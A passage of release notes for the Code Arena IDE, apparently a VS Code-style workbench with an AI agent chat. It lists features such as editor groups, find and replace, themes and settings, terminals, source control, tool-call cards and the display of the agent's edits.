  it is read off the UI thread. Ctrl+F opens VS Code's find widget (match case, regular
  expressions, N of M, F3 and Shift+F3). A file changed on disk is taken in when the tab has no
  changes of its own, else a bar offers Revert or Overwrite; closing a tab with changes asks Save,
  Don't Save or Cancel. The workbench's keys work while the editor has the focus.
- **Several terminals, and text selected in them.** New Terminal (Ctrl+Shift+` or the panel's +)
  and Kill (its bin); with two or more, VS Code's list of them at the panel's right. Drag to
  select (a double click a word, a triple click a line), Ctrl+Shift+C copies, a right-click copies
  a selection or else pastes; Terminal: Clear in the palette.
- **The Explorer's file operations, as VS Code's.** New File and New Folder typed in a row of the
  tree, a row renamed in place (F2, open tabs following it), a file or a folder deleted after a
  question (Delete) with a copy kept among the session's backups, a row's menu on a right-click
  (Copy Path and Copy Relative Path too), and the arrows to go through the tree. The driver makes,
  moves and deletes only inside the project, a link as a link.
- **Quick Open and the Command Palette in the native window**, VS Code's quick input: Ctrl+P (or a
  click on the command center) finds a file among 50,000 in about 2 ms a key, its matched letters
  lit; Ctrl+Shift+P (or `>`) runs a command, its keys shown; Ctrl+K Ctrl+T picks a colour theme,
  shown as the arrows move and kept on Enter.
- **Development builds optimise their dependencies**, so the native window built for trying it is
  as quick as the released one (Floem's layout, text and drawing are far too slow unoptimised).
- **Coder mode is VS Code's workbench.** An activity bar (VS Code's own icons), the primary side bar,
  the editor, the panel and a secondary side bar, with VS Code's sizes and the theme's colours.
  Six views (Explorer, Search, Changes, Outline, Agent, Terminal) start where VS Code puts them:
  the four first in the side bar, the agent in the secondary side bar, the terminal in the panel.
- **Views move as in VS Code and Visual Studio.** Drag a view's icon or tab to another container
  (where it may go lights up; a hidden one takes it at the window's edge), or right-click it:
  Move to Primary Side Bar, Secondary Side Bar or Panel. The side bar goes left or right, the panel
  to the bottom, left or right; Ctrl+B, Ctrl+Alt+B and Ctrl+J show and hide them, Ctrl+Shift+E,
  Ctrl+Shift+F, Ctrl+Alt+I and Ctrl+` show a view; Reset View Locations puts them back. Kept per
  folder, with the panes' sizes.

- **Colour themes in VS Code's own format.** Nine built in: Dark Modern, Light Modern, Dark+,
  Light+, Dark and Light High Contrast, Monokai, Solarized Dark and Light. Yours from `themes/` in
  the config folder, `~/.code-arena/themes` or the project's `.code-arena/themes`: a theme's JSON
  (`name`, `type`, `colors`, `tokenColors`, comments allowed, `include` followed) or a VS Code theme
  extension's folder (its `package.json` names its themes). A theme colours the whole page, the
  editor (its token colours too) and the terminals.
- **The Color Theme picker.** The Theme button, Ctrl+K Ctrl+T, or Preferences: Color Theme in the
  palette: ↑ and ↓ show each theme as it would be, Enter keeps it (`workbench.colorTheme` in your
  settings.json), Esc goes back. By default it follows the system: Dark Modern or Light Modern.
- **A setting changed from the IDE is checked as the schema says** (its kind, where it may be set,
  the edition's locks) and kept in your settings.json or the project's, its comments kept.
- **The IDE's session can carry on by itself.** What a command hands the agent as the next message
  (a plan's review, a goal's next turn) is run as the next turn in the IDE as in the terminal; Stop,
  or a turn that fails, ends the chain.
- **The IDE knows what the About box and Help need.** The session's state now carries the licence
  and its text, the source link, the log's place, the link to the Arena's manual and what this
  edition locks, each with why.
- **Show Outline is in the Command Palette.** `View: Show Outline` shows the Outline view from the
  palette of the native window, like the other views.
- **The IDE's settings are real settings.** Every editor, files, workbench, Explorer, source
  control, compare, terminal, debug, accessibility and language server setting of the old Code
  Arena (138, under VS Code's names) can be set in settings.json and is checked as it is read. A
  value of the wrong kind is not taken, and the status bar says which and why.
- **Settings in layers, and per language.** A setting comes from its default, then your
  settings.json, then the project's .code-arena/settings.json, then its .vscode/settings.json. A
  `"[python]": {…}` block in any of them wins for that language.
- **Settings files are followed live.** When a settings file is saved in the window or changed on
  disk, the window has the new values within half a second, also while the agent is answering. A
  changed colour theme recolours the window at once.
- **Open your settings as JSON.** Preferences: Open User Settings (JSON) and Preferences: Open
  Workspace Settings (JSON) open them as tabs, edited and saved like any file; your comments stay.
- **The chat's box takes several lines.** Shift+Enter starts a new line and the box grows with
  them; Up and Down bring back what you sent before (kept per folder, with the terminal's
  history); what you typed stays when you look elsewhere. With no thread yet, the box stands in the
  middle of the view under "What should we work on?" with first messages to start from.
- **One quick pick for every picker.** Pickers and input boxes share VS Code's look: a title,
  group headings, descriptions and details, live preview of the active row, a free-text row such as
  'Go to <path>', validation messages and a password mode with dots. Escape cancels.
- **Dialogs over the window.** Questions such as the Explorer's delete confirmation ask with
  VS Code's buttons: the default one, a destructive one, Escape to cancel and an optional checkbox.
- **Notifications.** Info, warning and error toasts appear in the bottom-right corner, three at
  most, with action buttons. They go away on their own unless they need an answer, and they stay
  in a list. The status bar's bell opens that list, shows a dot when there is something new, and
  has Clear All.
- **Menus.** Right-click menus have separators, checks, radios, submenus, key hints and keyboard
  navigation. The Explorer's context menu is one of them now.
- **Trees for long lists.** A virtual tree for views with many rows: arrow keys, Home and End,
  selecting several rows, folding, and actions on the row under the pointer.
- **Tool call cards.** Each call in an answer is a card with its tool's icon, its name and main
  argument, and where it stands: Waiting for you, Running with its seconds, a spinner and a bar, N
  of M done, Not allowed, Failed, Not run, or its count and time. Click a card to see what it was
  asked with (short values listed, long text as highlighted code, the rest as JSON) and its result:
  a file as code, search hits as links that open, records as a table you can sort, command output,
  or plain text, with '…' when the result was cut. A call that waits for you opens by itself and
  asks 'Allow TOOL to run with these arguments?'.
- **Tool runs fold into one line.** Two or more finished calls in a row fold into 'Used 5 tools ·
  read_file ×3, grep, run_shell', which opens to show their cards.
- **Open-file chip.** A read_file, edit_file or write_file call has a chip under it, such as
  'src/a.ts:12-14', that opens the file at those lines.
- **Tool cards in history.** A thread read back from the session shows each call's arguments and
  result, and a call that never ended shows as Not run.
- **Editor decorations.** Other parts of the window can now mark a file's text the way VS Code does:
  a glyph in the glyph margin that you can click; line backgrounds; colours, squiggles by severity,
  underlines and lines through on ranges; inline hints, end-of-line messages and ghost text; and
  marks in the overview ruler at the right edge.
- **Hovers on marks.** Resting the pointer on a marked range shows its message under the line after
  a short delay, and resting it on a glyph shows the glyph's title. The hover closes when the
  pointer moves off it, the editor scrolls or the caret moves.
- **Tables in answers.** A Markdown table in an answer is drawn in bordered columns, each as wide as
  its widest text. Click a header to sort by that column: ascending, then descending, then back to
  the order written. Numbers sort as numbers and empty cells go last. A table of more than 8 rows
  has a 'Filter rows' box.
- **Code blocks with a bar.** Each fenced block in an answer has a bar naming its file
  (```` ```ts:src/app.ts ````) or its language. The bar has Copy (says 'Copied'), Wrap Lines (on;
  turned off, the block scrolls sideways with line numbers) and Save as a File (asks for a path, and
  asks again before replacing a project file). When the block names a project file, it also has
  'Open NAME in the editor'.
- **Clickable links and file citations.** In an answer, links to the web open in the system's
  browser. Project files cited as `src/app.ts:12`, `:12-30`, `#L12`, `Program.cs(44,13)`, in
  relative links, in inline code or in plain text open in the editor at that line.
- **Selectable answer text.** Drag over an answer's text to select it, Ctrl+C copies it, and Ctrl+A
  selects the whole paragraph.
- **Replace in the editor.** Ctrl+H, or the chevron at the find widget's left, opens the replace
  row. Enter or Ctrl+Shift+1 replaces the selected match and goes to the next one. Ctrl+Alt+Enter
  replaces every match as one undo step. Preserve Case is Alt+P. With Use Regular Expression on, the
  replace text understands $1..$99, $& and $0, $$, \n and \t.
- **Whole word and Find in Selection.** In the find widget, Alt+W matches whole words only, and
  Alt+L limits the search to the selection (or to the caret's line). Alt+C and Alt+R toggle Match
  Case and Use Regular Expression. Each toggle has a tooltip that shows its key.
- **Find history and seeding.** Up and Down in the Find and Replace boxes bring back earlier
  entries. Ctrl+F with nothing selected starts from the word at the caret. Tab and Shift+Tab move
  between the two boxes, and workbench keys such as Ctrl+S still work while a box has focus.
- **Request bubbles show what came with them.** A request shows the words you typed, without the
  text attached with @. It also shows the part of an answer it replies to: two lines, with Show
  all/Show less and Go to the quoted answer, which scrolls to that answer and flashes it. Under the
  bubble, 'Sent with it' has a chip for each file and its lines, and clicking one opens the file at
  those lines. A skill run with /name gets a 'Used the skill name' card. A message the running
  answer read at its next step says 'Sent while it worked: read at its next step'.
- **Code Arena's own notes show in the thread.** A goal's next turn or a loop's report is now a
  centred 'Code Arena: …' line, where before it was dropped.
- **Request details are kept.** A session stores each request's details (as typed, quote, files,
  skill) when it is sent and sends them again with its messages, so a window that reconnects or
  opens the session later draws the same bubble.
- **The model's thinking, as VS Code shows it.** While the model thinks, its answer shows an open
  'Thinking… 12 s' block that ticks and keeps its newest words in view. When the answer begins it
  folds to 'Thought for 12 s' (', cut short' if it was cut), and a chat you open again shows
  'Thought process'.
- **Skip thinking.** A 'Skip thinking' pill on the thinking block tells the model to answer now; the
  block then says 'Answering now…'.
- **Answer footer.** Under a finished answer: Copy answer, the model, '· 12 s', and '· 8.6K in (73%
  cached) · 1.2K out' (exact counts in its tooltip). The session keeps it, so the footer is still
  there after a reload.
- **Pictures open in a tab of their own.** PNG, JPEG, GIF (first frame), WebP, BMP and ICO files
  show on a checkerboard, fitted to the editor. Click the picture (or the zoom item in the status
  bar) to see it at its own size and scroll it. The status bar shows its size in pixels (W × H) and
  in bytes, and the picture is drawn again when the file changes on disk.
- **Sounds and videos open in a tab with their name and size.** MP3, WAV, OGG, OPUS, FLAC, M4A, AAC,
  WEBA, MP4, WebM, OGV and MOV files have an 'Open in the system player' button.
- **An SVG has a preview.** It still opens as text, and the Open Preview button in the tab bar shows
  the drawing in its own colours, next to the text.
- **A file that cannot open says why in its tab.** The tab reads '<name> is not text (or not
  UTF-8)', '<name> is larger than 5 MB', or the read error, where before only the status bar
  mentioned it. Such tabs are kept with the layout like the others.
- **The chat follows only while you read its end.** Scrolled up more than 80 px, the thread stays
  put while the answer streams, and a 'Jump to the latest' button takes you back down.
- **Show earlier.** A long session opens on its last 30 turns. 'Show earlier (N more turns)' at the
  top brings 30 more each time and keeps your place.
- **How the turn stands, under the thread.** 'Working…' until the answer begins, a blinking block
  while it is written, and 'Waiting for the model…' between steps. Notices during a turn (retries,
  waits) are warning lines above the answer.
- **A page reloaded mid-turn sees the turn from its start.** Instead of a silent 'busy', it gets the
  thread before the turn and then everything the running turn has said so far.
- **An edit shows what it changed.** Under each edit in the chat, 'Changes to PATH' lists the changed
  lines with 3 lines around them. Each line has its old and new number, removed lines are red and added
  lines green, '⋮' marks skipped lines and '… N more changed lines' ends a long list. The edit also shows
  'new file' and its +N −M. It stays open while the turn runs. Clicking the path opens the file at its
  first change, and clicking a new line number opens that line. An answer whose only call is a
  successful edit shows just its diff.
- **N files changed.** Under a finished turn's last answer: the files its edits changed, each listed once
  with its +/− counts and the totals. Clicking a file opens the agent's compare of it.
- **/ menu of skills and commands in the chat.** Type / at the start of the chat box (or after a
  /name already chosen) to see "Skills and commands": the project's and your commands with their
  argument hints, and the skills. Names starting with what you typed come first, then names that
  contain it. A command hides a skill of the same name. ↑/↓ choose, Enter or Tab puts '/name ' in
  the box, and Enter on a name typed in full sends it. Esc closes the list; with the list closed,
  Esc drops the chosen /name and keeps your words.
- **Several skills in one message.** '/review /tests cart.rs' sends each named command or skill for
  the same words, one after the other.
- **@ mentions in the chat box.** Typing `@` lists the project's files and the folders they are in,
  ranked as Ctrl+P ranks them. You get 50 at a time ('Show N more', or Down past the last row), 'N
  of M matches', and a note when the project has more files than were listed. Up/Down choose, Enter
  or Tab puts `@path ` in the box (`@"a b.txt" ` for names with spaces), and Esc closes the list. A
  line range you type (`@cart.rs:12-30`) is kept and sends only those lines. Only typing opens the
  list.
- **Browse any folder with @.** A whole path after `@` (`/`, `~/`, `C:/`) lists that folder on this
  machine. Choosing a folder goes into it; choosing a file puts its whole path in the box.
- **Chips for what mentions sent.** Under a question, a chip names each file, folder or line range
  its mentions sent. Clicking a file's chip opens it at the first of its lines.
- **Model picker that describes each model.** The chat's model menu shows each model's window,
  longest answer and whether it uses tools, thinks or sees images (for example '128K context ·
  answers up to 16K · Tools · Thinks'). Models that cannot be loaded are dimmed. The thinking picker
  shows only while the model thinks.
- **Pickers work during a turn.** You can change the mode, the model or the thinking while an answer
  is being written. The pill shows your choice with a watch icon, the menu says 'Applies to the next
  turn', and the choice takes effect when the turn ends. Mode menu rows say what each mode lets run;
  Yolo is drawn in red and warns when chosen, Plan in the accent colour.
- **Agent header and More menu.** A '…' button over the chat opens its More menu (Open in a New
  Window, Hide the Chat, and what other parts add). Goal, Tasks (with a count of running jobs) and
  History buttons appear once their commands and views exist. The palette has Chat: Compact the
  Conversation, Chat: Hide the Chat, Chat: Show Tasks and Sub-agents, and Chat: Show This Folder's
  Sessions.
- **Change or take back what you sent while it works.** Each message sent while an answer is written
  waits in its own bubble at the thread's end ('Read at the next step', or 'Waits for the answer to
  end' for a command). Hover it to Edit it in place (Enter keeps the words, Escape leaves them) or
  Cancel it. Clear all takes them all back. One the answer already read says 'The message could not
  be changed.'
- **A message the answer read becomes its question.** Read at the next step, the bubble turns into a
  question marked 'Sent while it worked'. Read after the answer, its question takes the bubble's
  place. Matching is by number, not words, so two messages with the same words, or one changed
  since it was sent, are never mixed up. A window that comes in mid-answer sees the queue as it is
  now.
- **Editor groups.** Split the editor into up to eight groups, side by side or one under the other
  (Split Editor Ctrl+\, Split Editor Right/Left/Down/Up, Split Editor in Orthogonal Direction
  Ctrl+K Ctrl+\, Toggle Vertical/Horizontal Editor Layout Alt+Shift+0). Each group has its own tabs
  and its own tab shown, and a file open in two groups is one document. Drag the divider, move it
  5% with the arrow keys, or double-click it to share the room evenly; each group keeps at least
  10%. A group whose last tab closes goes.
- **Move between groups.** Move Editor into Next/Previous Group (Ctrl+Alt+Right/Left; past the last
  group it makes a new one), Focus First..Eighth Editor Group (Ctrl+1..8; one past the last splits),
  Focus Next/Previous/Left/Right/Above/Below Editor Group, Join All Editor Groups and Close Editor
  Group. Save, Close Editor and Find act on the group you are in.
- **Open to the Side and Show All Editors.** Open a file from the Explorer's menu in the group
  beside the one you are in. Show All Editors By Appearance (Ctrl+K Ctrl+P) lists every open editor
  under Group 1, Group 2 and so on.
- **Groups come back after a restart.** The groups, their tabs, the tab each shows, their sizes, the
  layout, the group you were in, and where each tab's caret and scroll were come back after a
  reload.
- **Copy, Edit, Answer again and Rewind to here on a question.** With the pointer over one of your
  questions in the Agent view you can copy its words. Edit asks it again in new words from a box that
  keeps its quote. Answer again gives the same answer, or a shorter or longer one, or one from another
  model or with other thinking (for that answer only), and can put the files back as they were. Rewind
  to here says how many messages go and which files would be put back or removed, and lets you take back
  the conversation, the code or both. Afterwards the question's words are back in the box.
- **Bracket colours and matching.** Brackets are coloured by how deeply they are nested, using the
  theme's editorBracketHighlight colours (an unexpected bracket shows in red), and the bracket at
  the caret is highlighted with its pair, or the pair the caret is inside (editor.matchBrackets,
  editor.bracketPairColorization.enabled).
- **The word and the selection found again.** Every place of the word at the caret is highlighted
  (editor.occurrencesHighlight), and so is every place of the selected text
  (editor.selectionHighlight).
- **Find matches marked.** All of the find widget's matches are highlighted, the current one in its
  own colour, and they show in the overview ruler.
- **Odd Unicode marked.** Invisible characters, and characters that could be taken for ASCII ones,
  are underlined outside comments, with VS Code's hover saying which character it is
  (editor.unicodeHighlight.ambiguousCharacters).
- **Links in the editor.** Hold Ctrl (Cmd on macOS) over an address or a project file path to
  underline it. Ctrl+click opens it: an address in the system browser, a file in the editor at its
  line.
- **Suggestions at the caret.** Typing a word's letters (editor.quickSuggestions) or pressing
  Ctrl+Space opens VS Code's suggest widget. It lists the words of the open documents
  (editor.wordBasedSuggestions), each row with its kind's icon and the typed letters lit. Up, Down,
  PageUp and PageDown move; Enter (editor.acceptSuggestionOnEnter: on, smart, off), Tab or a click
  takes one; Escape closes it. Ctrl+Space while it is open shows the focused suggestion's details
  beside it. With the widget closed, Tab completes the word as editor.tabCompletion says.
- **Ghost text in the editor.** An inline suggestion can be shown at the caret in grey
  (editor.inlineSuggest.enabled). Tab takes it and Escape drops it, as does moving the caret away.
- **Code folding.** Fold and unfold regions as in VS Code. A region is a block of deeper indentation
  or a `#region`/`#endregion` pair. Click the gutter chevrons (shown on hover, and always on a
  folded line), or use Fold (Ctrl+Shift+[), Unfold (Ctrl+Shift+]), Toggle Fold (Ctrl+K Ctrl+L), Fold
  All (Ctrl+K Ctrl+0), Unfold All (Ctrl+K Ctrl+J), Fold/Unfold Recursively (Ctrl+K Ctrl+[ / ]) or
  Fold Level 1-7 (Ctrl+K Ctrl+1...7). A folded line shows ⋯ on the fold background. Folds stay with
  each file while the window is open and move as you edit. `editor.folding` turns folding off.
- **Tabs work like VS Code's.** A file clicked in the Explorer opens as a preview that the next
  click replaces. A double click, an edit, a drag or Keep Open (Ctrl+K Enter) keeps it. Pin a tab
  (Ctrl+K Shift+Enter) to put it first and keep it from closing with the others. A middle click
  closes a tab. Drag a tab to reorder it, move it to another group, or drop it on a group's edge to
  split.
- **Tab menu and close commands.** The tab's menu has Close, Close Others, Close to the Right, Close
  Saved, Close All, Copy Path, Copy Relative Path, Reveal in Explorer View, Keep Open, Pin/Unpin,
  Split and Move to Group. Closing several tabs asks once about every unsaved file (Save, Don't
  Save, Cancel).
- **Move between editors.** Go Back and Go Forward (Alt+Left/Right), Reopen Closed Editor
  (Ctrl+Shift+T), Next and Previous Editor (Ctrl+PageDown/Up, Ctrl+Alt+PageDown/Up), Alt+1..9, Move
  Editor Left/Right (Ctrl+Shift+PageUp/Down). Copy the active file's path with Ctrl+K P, or its
  relative path with Ctrl+K Ctrl+Shift+C.
- **Editor settings applied live.** The editor follows `editor.fontFamily`, `fontSize`, `fontWeight`,
  `lineHeight`, `wordWrap` (off, on, wordWrapColumn, bounded), `rulers`, `lineNumbers` on/off,
  `renderWhitespace`, `renderLineHighlight`, `cursorBlinking` solid, `guides.indentation`,
  `scrollBeyondLastLine` and `emptySelectionClipboard` as soon as a settings file changes, a
  language's `[lang]` block first, in file tabs and in the person's settings files alike.
- **Toggle Word Wrap and font zoom.** Alt+Z wraps or unwraps the file on screen; View: Editor Font
  Zoom In, Out and Reset (and Ctrl with the mouse wheel when `editor.mouseWheelZoom` is on) zoom
  the editor's font in 10% steps.
- **View toggles write the setting.** Toggle Minimap, Toggle Sticky Scroll, Toggle Breadcrumbs and
  Toggle Render Whitespace write the person's settings.json, and the breadcrumbs follow
  `breadcrumbs.enabled`.
- **VS Code's editing commands in the editor.** Toggle Line Comment (Ctrl+/; Add and Remove with
  Ctrl+K Ctrl+C / Ctrl+K Ctrl+U) and Toggle Block Comment (Shift+Alt+A) use each language's own
  tokens. You can also use Move Line Up/Down (Alt+Up/Down), Copy Line Up/Down (Shift+Alt+Up/Down),
  Delete Line (Ctrl+Shift+K), Insert Line Below/Above (Ctrl+Enter, Ctrl+Shift+Enter), Indent/Outdent
  Line (Ctrl+], Ctrl+[, or Tab and Shift+Tab on selected lines) and Go to Bracket (Ctrl+Shift+\).
- **Multiple cursors and smart select.** Add Cursor Above/Below (Ctrl+Alt+Up/Down), Add Next
  Occurrence (Ctrl+D), Select All Occurrences (Ctrl+Shift+L), Add Cursors to Line Ends (Shift+Alt+I)
  and Expand/Shrink Selection (Shift+Alt+Right/Left).
- **Brackets and quotes close themselves.** As `editor.autoClosingBrackets` and
  `editor.autoClosingQuotes` say, a closer can be typed over, a selection is wrapped in the pair,
  and Backspace between a pair deletes both. Enter keeps the line's indent and indents after an
  opened bracket, as `editor.autoIndent` says.
- **Edit, Selection and right-click menus that work.** The Edit and Selection menus now run their
  commands, and right-clicking in the editor offers Cut, Copy, Paste and Command Palette....
- **Several rows selected in the Explorer.** Ctrl+click (Cmd on macOS) adds a row, Shift+click and
  Shift+arrows select a range, Ctrl+A selects all; Delete asks once for all of them.
- **Cut, Copy and Paste in the Explorer.** Ctrl+X, Ctrl+C and Ctrl+V (also in the row's menu) move
  or copy files and folders into the folder selected; a copy whose name is taken is named 'name
  copy.ext', 'name copy 2.ext'; open tabs follow a move; a folder is never pasted into itself.
- **Drag and drop in the Explorer.** Drag rows onto a folder, or below the rows for the top, to move
  them after VS Code's question ('Do not ask me again' turns off explorer.confirmDragAndDrop); hold
  Ctrl (Alt on macOS) to copy. Files dropped from the system are copied in, asking before one is
  replaced.
- **Auto reveal.** The file the editor shows is selected in the Explorer with its folders opened
  (explorer.autoReveal), and File: Reveal Active File in Explorer View does it on demand.
- **Open in Integrated Terminal** from a row's menu starts a shell in that folder.
- **Restore a deleted file.** The notification after deleting one row has a Restore button that puts
  it back.
- **Explorer rows say more.** File kind icons, a '…' row while a folder loads, the reason a folder
  could not be listed, and ↪ after a link.
- **Search options.** The Search view has Match Whole Word next to Match Case and Use Regular
  Expression, and its "…" button shows files to include and to exclude (comma-separated globs, as
  VS Code reads them: `*.rs`, `src`, `./src`). It searches 300 ms after you stop typing, says
  "Searching…", then "N results in M files" and a note when the results were cut. It lists every
  match on its own row with its line number and cuts a long line's start so the match shows. You
  can fold each file, and Collapse All, Refresh and Clear Search Results are in the view's title.
- **Replace in files.** Ctrl+Shift+H (or the chevron) shows the replace box. Replace All asks
  "Replace N results in M files?" and leaves files with unsaved changes as they are. You can also
  replace one file's matches or one match from its row. With a regex, `$1` puts a group back. Line
  endings stay as they were, and open tabs without changes take in the new text.
- **A search result opens as a preview with its match selected.** Find in Folder... in the
  Explorer's menu fills in files to include, and Edit > Find in Files and Replace in Files are in
  the menu. The query and options are kept with the folder and come back at the next start.
- **Source Control view.** Ctrl+Shift+G shows the repository's changes in Merge Changes, Staged
  Changes and Changes, each with its count. A row shows the file's name, its folder and git's
  coloured letter, and a deleted file is struck through. Hover a file or a group to Open File,
  Stage, Unstage or Discard. Discard asks first, and a file git does not track is kept aside rather
  than lost.
- **Commit box.** Type a message and press Ctrl+Enter, or click 'Commit N staged' ('Commit all' when
  nothing is staged, which stages everything first). Commit (Amend) is in the button's menu. A toast
  says 'Committed <hash>' or what git refused.
- **Changes tabs.** A click on a changed file opens 'name (Working Tree)', the working tree against
  the index. A staged file opens 'name (Index)', the index against HEAD. A file in conflict, or one
  git does not track, opens as it is.
- **Branch and badge.** The status bar shows the branch and the Source Control icon shows the count
  of changes. Both follow commits, checkouts and staging done in a terminal, since the driver
  watches git's own files. A folder without a repository offers Initialize Repository.
- **Git commands.** Git: Commit, Commit (Amend), Refresh, Stage All Changes, Unstage All Changes,
  Discard All Changes and Initialize Repository are in the palette.
- **Accept or revert the agent's changes.** In the Changes view, pointing at a file shows Open File,
  Revert and Accept. Revert asks first and says what it will do: a file the agent made is deleted,
  any other goes back to how it was. The view's title has Accept All Changes
  (codeArena.acceptAllChanges, also in the palette), Refresh, View as Tree or View as List, and
  Collapse All.
- **A menu on each changed file.** Right-click a file in the Changes view for Open Changes, Open
  File, Add to Chat, Explain These Changes, Fix These Changes, Accept, Revert, Copy Path and Copy
  Relative Path.
- **The agent's changes counted.** The status bar shows 'Agent changes: N files' and a click opens
  the view. The view's activity bar icon has the count as its badge. The list is asked for again
  when the view is shown and after each write by the agent, and an open diff tab closes once its
  file is accepted or reverted.
- **The Explorer's file menu matches VS Code's.** Right-clicking a file puts Open to the Side first.
  New File and New Folder now appear only on folders and on the empty part of the tree.
- **Find in Files starts from your selection.** Ctrl+Shift+F and Ctrl+Shift+H put the text selected
  on one line into the search box. Replace in Files puts the cursor in the search box unless that
  box was just filled from a selection.
- **Long lines scroll sideways.** A line wider than the editor now scrolls into view with the caret,
  with a horizontal scrollbar, instead of being cut off at the editor's edge.
- **Ctrl+PageUp and Ctrl+PageDown switch tabs in the editor.** They used to scroll a page there.
- **Sessions view.** The side bar's Sessions view lists this folder's sessions newest first under
  Today, Yesterday, Last 7 Days, Last 30 Days and Older. The one you are in has a dot that beats
  while an answer is written, a cloud marks a session kept with Arena, and 'not sent' shows until
  Arena has all of it. Rest the pointer on a row to see its title, message count and id, click it to
  take the session up, or use Fork on hover. The search box finds earlier sessions by their words.
  The foot shows the folder, the branch and the version.
- **New and forked sessions.** New Session (the + in the Sessions view, the chat's More menu, or
  `/clear` and `/new` in the input) starts a fresh session and keeps the last one. It stays on the
  same model, mode and thinking. Fork Session copies all of the session, and Fork from a Question...
  copies what came before the question you pick. While an answer is written these wait or say why.
- **Terminal links.** Ctrl+click a project path in terminal output (`src/main.rs:12:5`,
  `./src/a.rs`, or the full path under the project folder) to open it at that line and column.
  Ctrl+click a web address to open it in the browser. The link under the pointer is underlined.
- **Terminal settings apply live.** `terminal.integrated.fontFamily`, `fontSize`, `lineHeight`,
  `cursorStyle`, `cursorBlinking`, `scrollback`, `minimumContrastRatio` and `sendKeybindingsToShell`
  take effect as soon as they change, and the screen is fitted again to the new font.
- **Terminal tabs and panel.** Tabs read 'bash 1', 'bash 2' and gain '(ended)' when the shell exits.
  The panel then says 'The shell ended with exit code N.' A middle-click on a tab ends that
  terminal. The screen has a draggable scrollbar, the panel has a 'Hide the panel' chevron, and the
  status bar has a terminal toggle.
- **The session's own terminals show at once.** A terminal the session starts for a task, a run or a
  debuggee appears in the panel straight away. If the window falls behind the session's messages, it
  redraws every terminal from what it last showed.
- **Terminal shells.** A terminal runs the shell it is asked for, else `$SHELL`, else bash, else sh.
  It sets `TERM_PROGRAM=code-arena`, does not pass `ARENA_API_KEY` on, and at most 10 of your own
  terminals run at once.
- **Arena's colour themes and VS Code's most used.** Code Arena, Sakura, Midnight, Copper, Forest,
  Ocean and Lavender, each dark and light, beside One Dark Pro, One Light, Dracula, Alucard, GitHub
  Dark and Light, Nord, Nord Light, Monokai Light and Dark/Light (Visual Studio). A theme name
  copied from VS Code or an extension (Default Dark Modern, GitHub Dark Default, Atom One Light)
  reads as the theme here it stands for, and an unknown name gets the nearest one. In every theme
  the line numbers, suggestions and links are 4.5:1 or more on their background.
- **The theme follows the system.** With window.autoDetectColorScheme on (the default), the window
  wears workbench.preferredDarkColorTheme or workbench.preferredLightColorTheme, so a new window is
  Code Arena Dark. A workbench.colorTheme kept before now only counts once you pick a theme, which
  turns following off.
- **Color Theme picker as VS Code's.** Ctrl+K Ctrl+T (or Ctrl+K Ctrl+Alt+T) lists Follow the System,
  then the light, dark and high contrast themes, Code Arena's before yours, with the current one
  marked. The arrow keys show each theme at once, Escape goes back, and choosing one keeps it.
  Preferences: Toggle between Light/Dark Themes switches to the same theme's other mode.
- **Theme button in the activity bar.** It offers Light, Dark and System, plus a Color Theme
  submenu of the theme families. Choosing a family makes its two modes the preferred ones.
- **A refused setting is said.** When a setting can't be kept, a toast says why.
- **Activity bar menus.** Right-click an activity bar icon to hide it, move it to the panel, move it
  up or down, or dock it (Dock, Dock With every group, Float). Right-click the empty part of the bar
  to show or hide each view's icon, set the bar's position, or reset view locations.
- **Activity bar position.** Put the activity bar at the side, as a row at the top of the side bar,
  or hide it. Use the bar's menu or View: Move Activity Bar to Side/Top, Hide Activity Bar, or
  Toggle Activity Bar Visibility. The position and hidden icons are kept with the folder's layout.
- **Reorder by dragging.** Drag an icon within the activity bar to reorder it; a line shows where it
  goes. Drop a view from anywhere onto the bar to put it in the side bar at that place.
- **Panel tab menu and position.** Right-click a panel tab to move the view to the side bar or move
  the whole panel to the bottom, left or right (also View: Move Panel Left/Right/To Bottom). The
  panel keeps its size. Tabs that do not fit go under a '…' menu.
- **Activity bar foot buttons.** Terminal, Color Theme, Accounts, Manage, Help and About. Manage
  opens Command Palette, Color Theme and About until a part adds the Manage command.
- **Zen mode.** Ctrl+K Z (View: Toggle Zen Mode, View > Zen Mode) hides every part but the editor
  and goes full screen; pressing it again shows exactly what was there before, and a restart while
  in Zen shows the layout from before it.
- **Full screen.** F11 (View: Toggle Full Screen) fills the monitor and hides the title bar; F11
  again puts the window back where it was, maximized if it was. Where the window can't be placed
  (Wayland), it is maximized instead.
- **Panel position.** View: Move Panel Left, Move Panel Right, Move Panel To Bottom (also in the
  View menu, dimmed where the panel already is) put the panel beside or under the editor, keeping
  its tabs.
- **Title bar menus by keyboard.** Alt+F/E/S/V/G/R/T/H and F10 open the menus; the arrows, Home/End,
  Enter and Escape work in them, Left/Right go to the next menu, and the keys go back to the editor
  when the menu closes. Menus open under their own titles. Go > Go to File, Terminal > New/Kill
  Terminal and Help > Show All Commands now run their commands.
- **Window title.** The window is called '<folder> · Code Arena'.
- **Ctrl+0** (View: Focus into Primary Side Bar) shows the primary side bar.
- **A cheat code.** Type the Konami code where no box has the keys.
- **Quick Open modes.** Type `:12` or `:12:5` to go to a line and column of the file shown (Go to
  Line/Column, Ctrl+G, or click Ln/Col in the status bar). Type `path:12[:5]` to open a file at a
  line, `@` to list the file's symbols (Go to Symbol in Editor, Ctrl+Shift+O; `@:` groups them by
  kind), and `?` to list the modes. Ctrl+Enter opens a file to the side.
- **Recently opened and recently used.** With nothing typed, Quick Open lists the files you opened
  last first. The Command Palette lists the last 20 commands you ran under 'recently used', and both
  lists are kept with the folder. The palette also finds commands by id or by words in any order,
  and opens with F1 too, from the editor and the terminal.
- **Go menu.** Go to File, Go to Symbol in Editor and Go to Line/Column are now in the Go menu.
- **Breadcrumb pickers.** Click a folder in the breadcrumbs to list its files and open one ("No
  files here, only folders." when there are none). The file's part lists the files beside it, and
  each symbol part lists the symbols beside it with their kinds. Type to filter a list; Up, Down and
  Enter choose a row; Escape closes it.
- **Focus Breadcrumbs keys.** Focus and Select Breadcrumbs (Ctrl+Shift+.) and Focus Breadcrumbs
  (Ctrl+Shift+;) give the bar the keys. Left and Right move between parts, Enter, Space or Down open
  a part's list, and Escape goes back to the editor. `breadcrumbs.symbolPath` hides the symbols.
- **Outline filter, Collapse All and signatures.** The Outline has a Filter box that keeps the
  symbols matching it and the symbols they are in, a Collapse All button in its title, and a
  tooltip on each row with the symbol's definition line.
- **Plan view.** The Plan view shows the agent's working plan: its title, 'N/M done', goal and steps
  (Done, Doing, Blocked, To do) with 'Done when: `check` · passed|failed' (output on hover), 'after
  1, 2', file chips, the symbols it changes, impact and notes; Clear Plan in its title.
